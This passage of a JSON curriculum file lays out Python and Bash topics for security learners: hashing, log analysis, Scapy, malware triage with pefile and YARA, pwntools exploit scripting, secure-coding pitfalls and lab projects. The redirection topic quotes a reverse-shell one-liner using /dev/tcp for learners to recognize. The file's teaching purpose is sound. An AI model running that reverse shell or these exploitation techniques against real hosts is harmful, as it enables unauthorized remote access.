      "u": "https://docs.python.org/3/library/concurrent.futures.html"
     },
     {
      "l": "threading",
      "u": "https://docs.python.org/3/library/threading.html"
     }
    ],
    "video": []
   },
   {
    "t": "Hashing, randomness and the cryptography you may use",
    "sub": "B · Standard library for security work",
    "d": 2,
    "why": "IOCs are hashes, malware uses crypto you must recognize (XOR, RC4, AES), and your own tools must not mishandle secrets.",
    "learn": [
     [
      "Libraries",
      "hashlib (md5, sha1, sha256, sha512, blake2b, file_digest, pbkdf2_hmac, scrypt, hexdigest); hmac (new, compare_digest); secrets (token_bytes, token_hex, token_urlsafe, choice, compare_digest); os.urandom; random (why it is not for security); the cryptography package (Fernet, AES-GCM through hazmat, hashes, x509.load_pem_x509_certificate, serialization)"
     ],
     [
      "Concepts",
      "hash vs MAC vs encryption vs encoding; collision resistance (MD5 and SHA-1 are broken for signatures but still used as IOC identifiers); salting and slow password hashing; nonce reuse; authenticated encryption; constant-time comparison; never invent your own crypto"
     ],
     [
      "Techniques",
      "hash files in chunks; verify a download checksum; generate tokens with secrets; store passwords with scrypt or argon2; encrypt a file with Fernet; parse an X.509 certificate"
     ]
    ],
    "dep": "Done when: you can hash a 2 GB file in chunks, verify it against a published SHA-256, encrypt and decrypt a file with Fernet, and explain why random.random() must never make a token.",
    "r": "hashlib",
    "u": "https://docs.python.org/3/library/hashlib.html",
    "more": [
     {
      "l": "secrets",
      "u": "https://docs.python.org/3/library/secrets.html"
     },
     {
      "l": "hmac",
      "u": "https://docs.python.org/3/library/hmac.html"
     },
     {
      "l": "cryptography documentation",
      "u": "https://cryptography.io/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "The Security and Cryptography lecture covers hashing, key derivation and encryption"
     }
    ]
   },
   {
    "t": "Counting, collections and analysis",
    "sub": "B · Standard library for security work",
    "d": 2,
    "why": "Most detection ideas are counting inside a time window, and SQLite and pandas turn logs into questions you can ask.",
    "learn": [
     [
      "Libraries",
      "collections (Counter, defaultdict, deque, namedtuple); itertools (groupby, chain, islice, product, combinations); heapq (nlargest, nsmallest); bisect; statistics (mean, median, stdev); sqlite3 (connect, cursor, execute, executemany, fetchall, commit, row_factory, parameterized queries with ?); pandas basics (read_csv, DataFrame, groupby, value_counts, to_datetime, sort_values, merge, to_csv)"
     ],
     [
      "Techniques",
      "top-N offenders with Counter.most_common; sliding-window counts with a deque for brute-force detection; group events by hour; load a big log into SQLite and query it; flag outliers with simple thresholds"
     ],
     [
      "Concepts",
      "time windows; baselines; false positives; parameterized queries"
     ]
    ],
    "dep": "Done when: you can find hosts with more than 5 failed logins in any 60-second window using a deque, and answer \"top 10 source IPs per hour\" with SQLite.",
    "r": "collections",
    "u": "https://docs.python.org/3/library/collections.html",
    "more": [
     {
      "l": "sqlite3",
      "u": "https://docs.python.org/3/library/sqlite3.html"
     },
     {
      "l": "pandas documentation",
      "u": "https://pandas.pydata.org/docs/"
     },
     {
      "l": "statistics",
      "u": "https://docs.python.org/3/library/statistics.html"
     }
    ],
    "video": [
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lecture 7 (SQL) covers SQLite basics"
     },
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 2 covers dictionaries and counting"
     }
    ]
   },
   {
    "t": "Testing and debugging your tools",
    "sub": "B · Standard library for security work",
    "d": 2,
    "why": "A broken parser silently drops events, and tests with ugly input are your quality control.",
    "learn": [
     [
      "Tools",
      "pdb and breakpoint() (n, s, c, p, pp, l, b, w, q); pytest (assert, fixtures, parametrize, tmp_path, monkeypatch, raises, capsys); unittest (read); coverage.py (basics); ruff or flake8; python -X dev"
     ],
     [
      "Techniques",
      "test parsers with empty, huge, malformed, non-UTF-8 and injection-style inputs; log instead of print; reproduce with a minimal sample"
     ]
    ],
    "dep": "Done when: your log parser has pytest tests for empty, malformed, huge and non-UTF-8 lines, and you can step through a failing test with pdb.",
    "r": "pytest",
    "u": "https://docs.pytest.org/",
    "more": [
     {
      "l": "pdb",
      "u": "https://docs.python.org/3/library/pdb.html"
     },
     {
      "l": "Ruff",
      "u": "https://docs.astral.sh/ruff/"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 5: Unit Tests with pytest"
     },
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "The Debugging and Profiling lecture"
     }
    ]
   },
   {
    "t": "HTTP, APIs and web scraping",
    "sub": "C · Third-party libraries",
    "d": 2,
    "why": "Threat-intelligence enrichment and web testing scripts run on requests, and careless use leaks keys or hammers services.",
    "learn": [
     [
      "Libraries",
      "requests (get, post, put, delete, Session, headers, params, data, json, files, cookies, auth, timeout, verify, proxies, allow_redirects, stream, iter_content; response.status_code, headers, text, content, json(), raise_for_status); urllib3 Retry through HTTPAdapter; BeautifulSoup4 (find, find_all, select, get_text, attrs); lxml (XPath); httpx (read)"
     ],
     [
      "Concepts",
      "REST; pagination; rate limits and HTTP 429; exponential back-off; API keys in environment variables; never use verify=False in a real tool; robots.txt and terms of service; caching"
     ],
     [
      "Techniques",
      "query VirusTotal and AbuseIPDB style APIs with caching and limits; scrape public pages lightly for OSINT; log in to a lab web app with a session"
     ]
    ],
    "dep": "Done when: your script enriches a list of IPs through a free API with caching, retries and rate limiting, reads its key from an environment variable, and never disables TLS verification.",
    "r": "Requests documentation",
    "u": "https://requests.readthedocs.io/",
    "more": [
     {
      "l": "Beautiful Soup documentation",
      "u": "https://www.crummy.com/software/BeautifulSoup/bs4/doc/"
     },
     {
      "l": "VirusTotal API",
      "u": "https://docs.virustotal.com/"
     },
     {
      "l": "AbuseIPDB API",
      "u": "https://docs.abuseipdb.com/"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 4 covers calling APIs with requests and parsing JSON"
     },
     {
      "l": "CS50P Shorts: short topic videos (API calls, capture groups, classes, modules and packages, debugging, dictionaries)",
      "u": "https://cs50.harvard.edu/python/shorts/",
      "n": "The API Calls short"
     }
    ]
   },
   {
    "t": "Packets and PCAPs with Scapy",
    "sub": "C · Third-party libraries",
    "d": 3,
    "why": "PCAP analysis and understanding of network attacks both go through packets, and Scapy makes them scriptable.",
    "learn": [
     [
      "Libraries",
      "scapy (sniff, rdpcap, wrpcap, PcapReader, send, sendp, sr, sr1, srp, hexdump; layers Ether, ARP, IP, IPv6, TCP, UDP, ICMP, DNS, DNSQR, Raw)"
     ],
     [
      "Methods",
      "packet[IP].src, packet.haslayer, packet.summary, packet.show, packet.getlayer"
     ],
     [
      "Concepts",
      "layered packets; BPF filter syntax; TCP flags; checksums; flow reconstruction; promiscuous mode and capture permissions; crafting packets only in a lab"
     ],
     [
      "Techniques",
      "summarize a PCAP (top talkers, protocols, DNS queries); extract cleartext credentials from a lab capture; craft a SYN probe and an ARP request in a lab; flag duplicate ARP replies for different MACs"
     ]
    ],
    "dep": "Done when: you can read a PCAP, list the top 10 talkers and every DNS query, and flag an ARP-spoofing pattern.",
    "r": "Scapy documentation",
    "u": "https://scapy.readthedocs.io/",
    "more": [
     {
      "l": "Scapy (GitHub)",
      "u": "https://github.com/secdev/scapy"
     },
     {
      "l": "Wireshark display filter reference",
      "u": "https://www.wireshark.org/docs/dfref/"
     }
    ],
    "video": [
     {
      "l": "Scapy: packet manipulation and sniffing (HackerSploit, YouTube)",
      "u": "https://classcentral.com/course/youtube-scapy-packet-manipulation-sniffing-174809",
      "n": "Crafting and sniffing packets with Scapy"
     }
    ]
   },
   {
    "t": "Remote hosts, DNS and Windows logs from Python",
    "sub": "C · Third-party libraries",
    "d": 3,
    "why": "Fleet checks, alerting, DNS recon and Windows log parsing from Linux are routine, and Impacket shows what AD attacks look like on the wire so you can detect them.",
    "learn": [
     [
      "Libraries",
      "paramiko (SSHClient, connect, exec_command, open_sftp, SFTPClient get and put, load_system_host_keys, RejectPolicy vs AutoAddPolicy); smtplib and email (EmailMessage, send_message); dnspython (resolver.resolve, record types A, AAAA, MX, TXT, NS, CNAME); python-evtx (Evtx, records, xml); winreg (read); impacket (read and run the examples)"
     ],
     [
      "Concepts",
      "host-key verification (never auto-accept in real use); credential handling; what SMB, Kerberos and LDAP traffic looks like in detection; authorization before any remote action"
     ],
     [
      "Techniques",
      "run a read-only command on three lab hosts over SSH; parse .evtx files for event IDs on any OS; query DNS record types; send an alert email"
     ]
    ],
    "dep": "Done when: you can parse an .evtx file and list every 4624 and 4625 event with its source IP, and run a read-only command on a lab host over SSH with host-key checking on.",
    "r": "Paramiko documentation",
    "u": "https://docs.paramiko.org/",
    "more": [
     {
      "l": "dnspython (GitHub)",
      "u": "https://github.com/rthalley/dnspython"
     },
     {
      "l": "python-evtx (GitHub)",
      "u": "https://github.com/williballenthin/python-evtx"
     },
     {
      "l": "Impacket (GitHub)",
      "u": "https://github.com/fortra/impacket"
     }
    ],
    "video": [
     {
      "l": "Windows Event Logs: Zero to Hero (BSides Detroit 2017, 14 parts)",
      "u": "https://classcentral.com/classroom/youtube-windows-event-logs-zero-to-hero-nate-guagenti-adam-swan-138502",
      "n": "Which Windows logs exist and why; this is what python-evtx parses"
     }
    ]
   },
   {
    "t": "Malware and file triage — PE files, YARA and file types",
    "sub": "C · Third-party libraries",
    "d": 3,
    "why": "Static triage is the first minute of malware analysis, and it is easy to automate.",
    "learn": [
     [
      "Libraries",
      "pefile (PE, sections, get_entropy, DIRECTORY_ENTRY_IMPORT, DIRECTORY_ENTRY_EXPORT, get_imphash, timestamps, resources); yara-python (compile, match, rules from file or string); python-magic (from_file, from_buffer); hashlib; capstone (Cs, disasm, CS_ARCH_X86, CS_MODE_64); math.log2 for entropy"
     ],
     [
      "Concepts",
      "PE structure (DOS header, NT headers, .text, .data, .rdata, .rsrc, imports, exports); imphash; entropy and packers; file magic vs extension; static vs dynamic analysis; handle samples only inside a VM, never on your host"
     ],
     [
      "Techniques",
      "compute hashes, entropy and imports for a sample; flag suspicious imports (VirtualAlloc, WriteProcessMemory, CreateRemoteThread, InternetOpen); run YARA rules over a folder; disassemble a few instructions"
     ]
    ],
    "dep": "Done when: your tool prints hashes, entropy, imphash and suspicious imports for a benign sample, and a YARA match report for a folder of benign test files.",
    "r": "YARA documentation",
    "u": "https://yara.readthedocs.io/",
    "more": [
     {
      "l": "pefile (GitHub)",
      "u": "https://github.com/erocarrera/pefile"
     },
     {
      "l": "yara-python (GitHub)",
      "u": "https://github.com/VirusTotal/yara-python"
     },
     {
      "l": "python-magic (GitHub)",
      "u": "https://github.com/ahupp/python-magic"
     },
     {
      "l": "Capstone disassembler",
      "u": "https://www.capstone-engine.org/"
     },
     {
      "l": "MalAPI.io",
      "u": "https://malapi.io/"
     }
    ],
    "video": [
     {
      "l": "Malware Analysis Bootcamp (HackerSploit, YouTube playlist)",
      "u": "https://classcentral.com/course/youtube-malware-analysis-53184",
      "n": "Hashes, strings, packers, the PE header and writing YARA rules"
     },
     {
      "l": "PE File Format Basics for Malware Analysis and Reverse Engineering (Dr Josh Stroschein)",
      "u": "https://classcentral.com/classroom/youtube-mm-08-pe-file-format-basics-for-malware-analysis-and-reverse-engineering-306606",
      "n": "PE headers for analysts"
     },
     {
      "l": "Malware Armor (Tyler Halfpop, 35 parts)",
      "u": "https://classcentral.com/classroom/youtube-119-malware-armor-tyler-halfpop-258244",
      "n": "XOR, packers and YARA"
     },
     {
      "l": "Malware Analysis in 5+ Hours, free course (HuskyHacks, YouTube; also linked in the main roadmap)",
      "u": "https://www.youtube.com/watch?v=qA0YcYMRWyI",
      "n": "Full triage course"
     }
    ]
   },
   {
    "t": "CTF and exploit scripting with pwntools",
    "sub": "C · Third-party libraries",
    "d": 3,
    "why": "Binary exploitation courses assume pwntools, so you need it to learn exploitation and to read public exploit code.",
    "learn": [
     [
      "Libraries",
      "pwntools (process, remote, ELF, ROP, context.arch, context.log_level, p32, p64, u32, u64, flat, cyclic, cyclic_find, asm, disasm, recv, recvuntil, recvline, send, sendline, sendafter, interactive, gdb.attach, log.info); struct (fallback); pycryptodome (AES, XOR helpers); z3-solver (Int, BitVec, Solver basics)"
     ],
     [
      "Concepts",
      "offsets and padding; little-endian packing; information leaks; return addresses; local vs remote; ASLR effects"
     ],
     [
      "Techniques",
      "send a cyclic pattern to find an offset; build a payload with flat(); script an interactive service; solve a simple XOR or crypto challenge"
     ]
    ],
    "dep": "Done when: you have solved three beginner binary challenges with pwntools scripts and can explain every line of your exploit.",
    "r": "pwntools documentation",
    "u": "https://docs.pwntools.com/",
    "more": [
     {
      "l": "pwntools (GitHub)",
      "u": "https://github.com/Gallopsled/pwntools"
     },
     {
      "l": "pwn.college",
      "u": "https://pwn.college/"
     },
     {
      "l": "Nightmare (free binary exploitation course)",
      "u": "https://guyinatuxedo.github.io/"
     }
    ],
    "video": [
     {
      "l": "Basic stack buffer overflow, return to a win function (CryptoCat, YouTube, 8 parts)",
      "u": "https://classcentral.com/classroom/youtube-basic-stack-buffer-overflow-with-parameters-retro2win-intigriti-1337up-ctf-2024-408214",
      "n": "A pwntools exploit built step by step"
     },
     {
      "l": "Format string vulnerability tutorial (CryptoCat, YouTube, 9 parts)",
      "u": "https://classcentral.com/classroom/youtube-format-string-vulnerability-floor-mat-store-intigriti-1337up-live-ctf-2023-408224",
      "n": "A pwntools format-string exploit"
     }
    ]
   },
   {
    "t": "Secure Python — mistakes to avoid and to recognize",
    "sub": "D · Secure Python",
    "d": 3,
    "why": "You will read vulnerable Python in code review, CTFs and malware, and your own tools must not be the weak link.",
    "learn": [
     [
      "Functions",
      "eval, exec, compile, __import__, pickle.load and loads, marshal.loads, yaml.load (vs safe_load), os.system, os.popen, tempfile.mktemp, subprocess with shell=True, requests with verify=False, str.format on untrusted templates"
     ],
     [
      "Concepts",
      "injection (command, SQL, path); unsafe deserialization; zip slip (extracting archives without checking paths); path traversal; hard-coded credentials; random vs secrets; assert removed under -O; ReDoS; XML entity attacks; debug modes left on"
     ],
     [
      "Tools",
      "bandit, pip-audit, defusedxml"
     ],
     [
      "Techniques",
      "run Bandit and fix every finding; write the vulnerable and fixed version of each mistake; use parameterized SQL; use shell=False; validate paths with realpath and commonpath"
     ]
    ],
    "dep": "Done when: you have written a tiny script with five of these flaws, exploited each in a lab, fixed each, and Bandit reports clean on the fixed version.",
    "r": "Bandit documentation",
    "u": "https://bandit.readthedocs.io/",
    "more": [
     {
      "l": "pickle (see the warning at the top)",
      "u": "https://docs.python.org/3/library/pickle.html"
     },
     {
      "l": "OWASP Deserialization Cheat Sheet",
      "u": "https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html"
     },
     {
      "l": "defusedxml (GitHub)",
      "u": "https://github.com/tiran/defusedxml"
     }
    ],
    "video": []
   },
   {
    "t": "Project: log analyzer",
    "sub": "E · Proof projects",
    "d": 2,
    "why": "This is the most common first tool a SOC or IR analyst writes, and it proves parsing, counting and time handling.",
    "learn": [
     [
      "Techniques",
      "parse auth or web logs with regex and named groups; count top offenders with Counter; find bursts with a sliding window; output a UTC timeline; JSON and CSV output; argparse interface; pytest tests with bad input"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, sample input and output, and tests for malformed lines.",
    "r": "Splunk BOTS v3 datasets (sample logs)",
    "u": "https://github.com/splunk/botsv3",
    "more": [
     {
      "l": "Loghub (public log datasets)",
      "u": "https://github.com/logpai/loghub"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "The Data Wrangling lecture shows the thinking behind log analysis"
     }
    ]
   },
   {
    "t": "Project: concurrent port scanner and banner grabber (lab only)",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves sockets, concurrency, ipaddress and safe defaults.",
    "learn": [
     [
      "Techniques",
      "expand a CIDR with ipaddress; connect scan with timeouts; thread pool or asyncio with a concurrency limit; banner grab; JSON output; refuse to scan anything outside an allow-listed range"
     ]
    ],
    "dep": "Done when: your repository has the scanner, a README that states it is for lab use only, and a configurable rate limit.",
    "r": "socket",
    "u": "https://docs.python.org/3/library/socket.html",
    "more": [
     {
      "l": "asyncio",
      "u": "https://docs.python.org/3/library/asyncio.html"
     }
    ],
    "video": [
     {
      "l": "Python 102: building a port scanner (The Cyber Mentor, YouTube)",
      "u": "https://classcentral.com/course/youtube-zero-to-hero-pentesting-episode-3-python-102-building-a-terrible-port-scanner-and-a-giveaway-179942",
      "n": "A starting scanner"
     },
     {
      "l": "Network programming with Python (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-network-programming-with-python-course-build-a-port-scanner-mailing-client-chat-room-ddos-104993",
      "n": "Sockets and a port scanner"
     }
    ]
   },
   {
    "t": "Project: IOC enrichment tool",
    "sub": "E · Proof projects",
    "d": 2,
    "why": "It proves HTTP APIs, caching, rate limiting and secret handling, which is daily SOC work.",
    "learn": [
     [
      "Techniques",
      "read IPs, domains and hashes from stdin or a file; query free threat-intel APIs; cache results in SQLite; back off on HTTP 429; read keys from environment variables; write a ranked report"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, no committed keys, and tests that run without network access.",
    "r": "Requests documentation",
    "u": "https://requests.readthedocs.io/",
    "more": [
     {
      "l": "sqlite3",
      "u": "https://docs.python.org/3/library/sqlite3.html"
     }
    ],
    "video": [
     {
      "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
      "u": "https://cs50.harvard.edu/python/",
      "n": "Lecture 4: APIs"
     }
    ]
   },
   {
    "t": "Project: PCAP summarizer",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves packet parsing and gives you a tool you will use on every network investigation.",
    "learn": [
     [
      "Techniques",
      "read a PCAP with Scapy; top talkers, protocol counts, DNS queries, HTTP hosts, TLS server names; flag ARP anomalies; write a short report"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, a benign sample PCAP and a sample report.",
    "r": "Scapy documentation",
    "u": "https://scapy.readthedocs.io/",
    "more": [
     {
      "l": "Malware-Traffic-Analysis.net (practice PCAPs)",
      "u": "https://www.malware-traffic-analysis.net/"
     }
    ],
    "video": [
     {
      "l": "Scapy: packet manipulation and sniffing (HackerSploit, YouTube)",
      "u": "https://classcentral.com/course/youtube-scapy-packet-manipulation-sniffing-174809",
      "n": "One video on crafting and sniffing packets with Scapy"
     }
    ]
   },
   {
    "t": "Project: file triage tool",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves binary parsing, hashing and rule matching, which is the first minute of malware analysis.",
    "learn": [
     [
      "Techniques",
      "walk a folder; hash with SHA-256; detect type with magic bytes; parse PE headers with pefile; entropy per section; match YARA rules; write JSON"
     ]
    ],
    "dep": "Done when: your repository has the tool, a README, and results on benign sample files only.",
    "r": "pefile (GitHub)",
    "u": "https://github.com/erocarrera/pefile",
    "more": [
     {
      "l": "YARA documentation",
      "u": "https://yara.readthedocs.io/"
     }
    ],
    "video": [
     {
      "l": "Malware Analysis Bootcamp (HackerSploit, YouTube playlist)",
      "u": "https://classcentral.com/course/youtube-malware-analysis-53184",
      "n": "Hashes, strings, PE header, YARA"
     }
    ]
   }
  ],
  "guide": "Use CS50P as the spine: watch Lectures 0 to 9 in order and do each problem set. Then switch to the security videos: The Cyber Mentor's course and the port-scanner video for sockets, HackerSploit's Scapy video for packets, and the malware-triage videos before the file-triage project. Treat the official library pages in each topic as reference, not front-to-back reading.",
  "courses": [
   {
    "l": "CS50P: Harvard's Introduction to Programming with Python (10 lectures, free)",
    "u": "https://cs50.harvard.edu/python/",
    "n": "Lectures: 0 Functions and Variables, 1 Conditionals, 2 Loops, 3 Exceptions, 4 Libraries, 5 Unit Tests, 6 File I/O, 7 Regular Expressions, 8 Object-Oriented Programming, 9 Et Cetera"
   },
   {
    "l": "Python for Everybody (Dr. Chuck, free)",
    "u": "https://www.py4e.com/",
    "n": "Lectures on variables, conditionals, functions, loops, strings, files, lists, dictionaries, tuples, regular expressions, networks and web data, databases"
   },
   {
    "l": "MIT 6.100L Introduction to CS and Programming Using Python (OCW, free lectures)",
    "u": "https://ocw.mit.edu/courses/6-100l-introduction-to-cs-and-programming-using-python-fall-2022/",
    "n": "University lectures with problem sets"
   },
   {
    "l": "Python for Beginners, full course (The Cyber Mentor, YouTube, 20 videos)",
    "u": "https://classcentral.com/classroom/youtube-python-for-beginners-full-course-108999",
    "n": "Security-flavored beginner course that ends with building a port scanner"
   },
   {
    "l": "Python 102: building a port scanner (The Cyber Mentor, YouTube)",
    "u": "https://classcentral.com/course/youtube-zero-to-hero-pentesting-episode-3-python-102-building-a-terrible-port-scanner-and-a-giveaway-179942",
    "n": "One video: sockets and a simple scanner"
   },
   {
    "l": "Network programming with Python (freeCodeCamp, YouTube)",
    "u": "https://classcentral.com/classroom/freecodecamp-network-programming-with-python-course-build-a-port-scanner-mailing-client-chat-room-ddos-104993",
    "n": "Sockets, a port scanner and a mail client"
   },
   {
    "l": "Scapy: packet manipulation and sniffing (HackerSploit, YouTube)",
    "u": "https://classcentral.com/course/youtube-scapy-packet-manipulation-sniffing-174809",
    "n": "One video on crafting and sniffing packets with Scapy"
   },
   {
    "l": "Malware Analysis Bootcamp (HackerSploit, YouTube playlist)",
    "u": "https://classcentral.com/course/youtube-malware-analysis-53184",
    "n": "File type identification, hashes, strings, packers, the PE header, the resources section, classification, creating YARA rules, a Ghidra analysis of Stuxnet"
   }
  ]
 },
 {
  "id": 3,
  "code": "SH",
  "title": "Bash and the Linux shell",
  "tagline": "The glue of every Linux investigation.",
  "level": "Level 3 · Build",
  "why": "Linux servers, containers, CTF machines and most security tools are driven from the shell, and it is what you have on a compromised host with no Python.",
  "canDo": "Live in the terminal, chain tools into pipelines, write safe scripts with argument and error handling, collect Linux triage evidence, and recognize malicious shell.",
  "stop": [
   "zsh or fish customization and plugin hunting",
   "Writing large programs in Bash (move to Python at about 150 lines)",
   "Obscure builtins and parameter-expansion tricks beyond the list",
   "Full system-administration certification topics"
  ],
  "gate": "your repository with the ten log one-liners, the Linux triage collector and the file-integrity monitor.",
  "subs": [
   "A · Shell fundamentals",
   "B · Pipelines and text tools",
   "C · Scripts and robustness",
   "D · System, network and triage",
   "E · Safe and unsafe shell",
   "F · Proof projects"
  ],
  "topics": [
   {
    "t": "How the shell works — processes, environment and startup files",
    "sub": "A · Shell fundamentals",
    "d": 1,
    "why": "Startup files and PATH are persistence and hijack points, and shell history is evidence.",
    "learn": [
     [
      "Concepts",
      "terminal vs shell vs kernel; login, interactive and non-interactive shells; PATH and command lookup order; environment vs shell variables; exit status; subshells; builtins vs external commands; history; aliases"
     ],
     [
      "Commands",
      "type, which, command -v, hash, env, printenv, export, unset, alias, history, source, exec, echo $?"
     ],
     [
      "Techniques",
      "find where a command comes from; read startup files (/etc/profile, ~/.profile, ~/.bash_profile, ~/.bashrc, ~/.bash_logout); read ~/.bash_history and know HISTFILE and HISTCONTROL can hide it"
     ]
    ],
    "dep": "Done when: you can say which file runs on login and which on opening a terminal, show where any command comes from with type, and explain how a writable directory early in PATH becomes a privilege-escalation path.",
    "r": "GNU Bash manual",
    "u": "https://www.gnu.org/software/bash/manual/",
    "more": [
     {
      "l": "Greg's Wiki: BashGuide",
      "u": "https://mywiki.wooledge.org/BashGuide"
     },
     {
      "l": "Linux Journey",
      "u": "https://linuxjourney.com/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 1: course overview and the shell"
     },
     {
      "l": "Bash Scripting Tutorial for Beginners (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-bash-scripting-tutorial-for-beginners-161716",
      "n": "Beginner basics"
     }
    ]
   },
   {
    "t": "Quoting, expansion and globbing",
    "sub": "A · Shell fundamentals",
    "d": 2,
    "why": "Quoting mistakes are command-injection and file-deletion bugs, and obfuscated shell malware abuses expansion.",
    "learn": [
     [
      "Concepts",
      "single vs double quotes; backslash; word splitting and IFS; pathname globbing; brace expansion; tilde expansion; parameter expansion; command substitution; arithmetic expansion; order of expansions"
     ],
     [
      "Syntax",
      "\"$var\", ${var}, ${var:-default}, ${var:=default}, ${var:?message}, ${#var}, ${var#pattern}, ${var##pattern}, ${var%pattern}, ${var%%pattern}, ${var/pat/rep}, ${var//pat/rep}, ${var^^}, ${var,,}, $(cmd), $((expr)), {a,b,c}, {1..10}, *, ?, [abc]"
     ],
     [
      "Techniques",
      "always quote variables; use \"$@\"; handle filenames with spaces, newlines and a leading dash; prefer printf to echo"
     ]
    ],
    "dep": "Done when: you can predict the output of ten tricky expansion lines and fix a script that breaks on filenames with spaces.",
    "r": "BashPitfalls",
    "u": "https://mywiki.wooledge.org/BashPitfalls",
    "more": [
     {
      "l": "Shell expansions (Bash manual)",
      "u": "https://www.gnu.org/software/bash/manual/html_node/Shell-Expansions.html"
     },
     {
      "l": "explainshell",
      "u": "https://explainshell.com/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 2: Shell Tools and Scripting"
     },
     {
      "l": "Bash Script with Practical Examples, full course (Amigoscode, YouTube)",
      "u": "https://classcentral.com/classroom/youtube-bash-script-with-practical-examples-full-course-92914",
      "n": "Practical scripts"
     }
    ]
   },
   {
    "t": "Redirection, pipes and file descriptors",
    "sub": "A · Shell fundamentals",
    "d": 2,
    "why": "Evidence capture, log filtering and spotting reverse shells all depend on redirection.",
    "learn": [
     [
      "Concepts",
      "stdin (0), stdout (1), stderr (2); file descriptors; pipes; here-documents and here-strings; process substitution; named pipes; /dev/null; /dev/tcp pseudo-files; pipeline exit status"
     ],
     [
      "Syntax",
      ">, >>, <, 2>, 2>&1, &>, |, |&, <<EOF, <<<, <(cmd), >(cmd), exec 3<>file"
     ],
     [
      "Commands",
      "tee, mkfifo, cat"
     ],
     [
      "Techniques",
      "send stdout and stderr to separate files; capture output while displaying it; discard noise; recognize bash -i >& /dev/tcp/HOST/PORT 0>&1 as a reverse shell"
     ]
    ],
    "dep": "Done when: you can run a command with stdout in one file and stderr in another, and explain every symbol in a reverse-shell one-liner without running it.",
    "r": "Redirections (Bash manual)",
    "u": "https://www.gnu.org/software/bash/manual/html_node/Redirections.html",
    "more": [
     {
      "l": "BashFAQ",
      "u": "https://mywiki.wooledge.org/BashFAQ"
     },
     {
      "l": "explainshell",
      "u": "https://explainshell.com/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 1 covers pipes and redirection"
     },
     {
      "l": "Bash Scripting Tutorial for Beginners (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-bash-scripting-tutorial-for-beginners-161716",
      "n": "15 parts: introduction, basic commands, first script, variables and more"
     }
    ]
   },
   {
    "t": "Files, permissions and ownership",
    "sub": "A · Shell fundamentals",
    "d": 2,
    "why": "Privilege-escalation checks and forensic timelines are find and stat.",
    "learn": [
     [
      "Commands",
      "ls -la, stat, file, find (-name, -iname, -type, -size, -mtime, -mmin, -newer, -perm, -user, -nouser, -exec ... {} +, -print0, -prune, -maxdepth), chmod (octal and symbolic), chown, chgrp, umask, ln -s, cp -a, mv, rm, mkdir -p, touch -t, du, df, readlink -f, getfacl, lsattr, strings, xxd, hexdump -C, sha256sum, md5sum, basename, dirname"
     ],
     [
      "Concepts",
      "inodes; permission bits (rwx for user, group, other); setuid, setgid and the sticky bit; mtime, atime and ctime; hidden files; symlinks vs hard links; /tmp and /dev/shm"
     ],
     [
      "Techniques",
      "find SUID and SGID files; find world-writable files and files owned by no user; find files changed in the last day; build a timeline from mtime and ctime"
     ]
    ],
    "dep": "Done when: you can list every SUID binary, every world-writable file outside /tmp, and every file changed in the last day, and say which would worry you.",
    "r": "GNU findutils manual",
    "u": "https://www.gnu.org/software/findutils/manual/html_mono/find.html",
    "more": [
     {
      "l": "GTFOBins",
      "u": "https://gtfobins.github.io/"
     },
     {
      "l": "Linux Journey",
      "u": "https://linuxjourney.com/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 1 covers files, permissions and the filesystem"
     },
     {
      "l": "Bash Scripting Tutorial for Beginners (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-bash-scripting-tutorial-for-beginners-161716",
      "n": "15 parts: introduction, basic commands, first script, variables and more"
     }
    ]
   },
   {
    "t": "Text-processing toolkit for logs",
    "sub": "B · Pipelines and text tools",
    "d": 2,
    "why": "This is the fastest way to answer a log question on any Linux box, and it is what you use on a compromised host with no Python.",
    "learn": [
     [
      "Commands",
      "grep (-E, -F, -i, -v, -r, -n, -o, -c, -w, -A, -B, -C); sed (s///g, -n with p, -i, -E, address ranges, d, y); awk (-F, $1 to $NF, NR, NF, BEGIN, END, patterns, printf, associative arrays, -v); cut (-d, -f, -c); sort (-u, -n, -r, -k, -t, -h); uniq (-c, -d); tr (-d, -s); head and tail (-n, -f, -F); wc -l; paste; join; comm; diff; xargs (-n, -I, -P, -0); column -t; tee; jq (select, map, keys, -r, @csv); zcat and zgrep; less"
     ],
